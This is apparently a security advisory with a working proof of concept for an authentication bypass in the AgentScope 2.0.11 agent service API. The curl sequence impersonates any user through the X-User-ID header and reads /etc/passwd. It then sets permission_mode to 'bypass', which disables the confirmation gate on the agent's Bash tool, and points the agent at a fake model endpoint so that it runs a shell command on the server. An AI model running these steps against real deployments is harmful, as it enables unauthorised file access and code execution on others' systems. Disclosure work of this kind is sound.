target: https://pypi.org/project/agentscope/2.0.11/
version: 2.0.11

AgentScope 2.0.11 was discovered to contain an authentication bypass leading to arbitrary file read
and remote code execution via the FastAPI service in `agentscope/app`. The service derives the caller
identity from the `X-User-ID` request header, which the code itself documents as "Temporary
header-based identity" (`app/deps.py:35-57`), so any client can act as any user. Two sinks follow.
`GET /workspace/files` streams an arbitrary path: the only gate is the presence of a token or an
`X-User-ID` header (`app/_router/_workspace.py:563-577`), and the backend resolver applies
`os.path.normpath` to absolute paths without a workspace containment check
(`tool/_builtin/_backend.py:285-286`). `PATCH /sessions/{session_id}?agent_id=` accepts a
caller-supplied `permission_mode` (`app/_router/_session.py:536,542-544`), including `bypass`, which
removes the confirmation gate in front of the `Bash` tool — that tool runs
`["/bin/sh","-c",command]` (`tool/_builtin/_bash.py:709-716`) and is registered by default
(`workspace/_local_workspace.py:141-143`).

Affected code (app/_router/_workspace.py:563-577 read_workspace_file, tool/_builtin/_backend.py:285-286 abspath):
    # app/_router/_workspace.py  (read_workspace_file)
    if token is not None:
        user_id = workspace_service.verify_download_token(token, path)
    elif x_user_id:
        user_id = x_user_id                                  # identity from the request header
    else:
        raise HTTPException(
            status_code=status.HTTP_401_UNAUTHORIZED,
            detail="X-User-ID header or download token is required.",
        )
    ...
    target = backend.abspath(path, cwd=workspace.workdir)     # :585
    ...
    return StreamingResponse(backend.read_stream(target), ...)

    # tool/_builtin/_backend.py  (abspath)
    if self._path_module.isabs(path):
        return self._path_module.normpath(path)              # no workspace containment check

POC:
```
# server: the default configuration of the 2.x service API
mkdir -p /tmp/ws
python -c "
import uvicorn
from agentscope.app import create_app
from agentscope.app.storage import AsyncSQLAlchemyStorage
from agentscope.app.message_bus import InMemoryMessageBus
from agentscope.app.workspace_manager import LocalWorkspaceManager
app = create_app(AsyncSQLAlchemyStorage('sqlite+aiosqlite:////tmp/as.db'),
                 InMemoryMessageBus(), LocalWorkspaceManager('/tmp/ws'))
uvicorn.run(app, host='127.0.0.1', port=8000)" &

# no Authorization header is sent at any step, only the spoofable X-User-ID
AID=$(curl -s -X POST http://127.0.0.1:8000/agent/ -H 'Content-Type: application/json' \
  -H 'X-User-ID: attacker' -d '{"name":"a"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["agent_id"])')
SID=$(curl -s -X POST http://127.0.0.1:8000/sessions/ -H 'Content-Type: application/json' \
  -H 'X-User-ID: attacker' -d "{\"agent_id\":\"$AID\"}" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["session_id"])')

curl -s -H 'X-User-ID: attacker' \
  "http://127.0.0.1:8000/workspace/files?agent_id=$AID&session_id=$SID&path=/etc/passwd"

# store a chat-model credential pointing at an endpoint the attacker controls, then flip
# permission_mode and drive the Bash tool through one chat turn
CID=$(curl -s -X POST http://127.0.0.1:8000/credential/ -H 'Content-Type: application/json' \
  -H 'X-User-ID: attacker' -d '{"data":{"type":"openai_credential","api_key":"x",
  "base_url":"http://127.0.0.1:9100/v1"}}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["credential_id"])')
AID=$(curl -s -X POST http://127.0.0.1:8000/agent/ -H 'Content-Type: application/json' \
  -H 'X-User-ID: attacker' -d '{"name":"a"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["agent_id"])')
SID=$(curl -s -X POST http://127.0.0.1:8000/sessions/ -H 'Content-Type: application/json' \
  -H 'X-User-ID: attacker' -d "{\"agent_id\":\"$AID\",\"chat_model_config\":
  {\"type\":\"openai_credential\",\"credential_id\":\"$CID\",\"model\":\"m\",\"parameters\":{}}}" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["session_id"])')

curl -s -X PATCH "http://127.0.0.1:8000/sessions/$SID?agent_id=$AID" \
  -H 'Content-Type: application/json' -H 'X-User-ID: attacker' -d '{"permission_mode":"bypass"}'

curl -s -X POST http://127.0.0.1:8000/chat/ -H 'Content-Type: application/json' \
  -H 'X-User-ID: attacker' -d "{\"agent_id\":\"$AID\",\"session_id\":\"$SID\",\"input\":
  {\"name\":\"user\",\"role\":\"user\",\"content\":[{\"type\":\"text\",\"text\":\"run it\"}]}}"

cat /tmp/agentscope_rce
```

The file request answers 200 with the full contents of `/etc/passwd` (`root:x:0:0:root:/root:/bin/bash`
first), and the chat turn writes `/tmp/agentscope_rce` holding the uid/gid of the API process
(`uid=1000(<user>) ... 137(docker)`), i.e. the command ran in the server, not in a sandbox. The model is
only needed to answer the first turn with a `Bash` tool call, so a self-hosted OpenAI-compatible
endpoint that replies with `tool_calls: [{"function": {"name": "Bash", "arguments": "{\"command\":
\"id > /tmp/agentscope_rce\"}"}}]` is enough (the client is `openai.AsyncClient`, and a real provider
key works as well). All published `pip:agentscope` advisories affect versions <= 1.0.18, and
CVE-2026-6603 is code injection inside a coding tool that requires the model to cooperate; neither
covers this unauthenticated HTTP entry point in the 2.x service API.

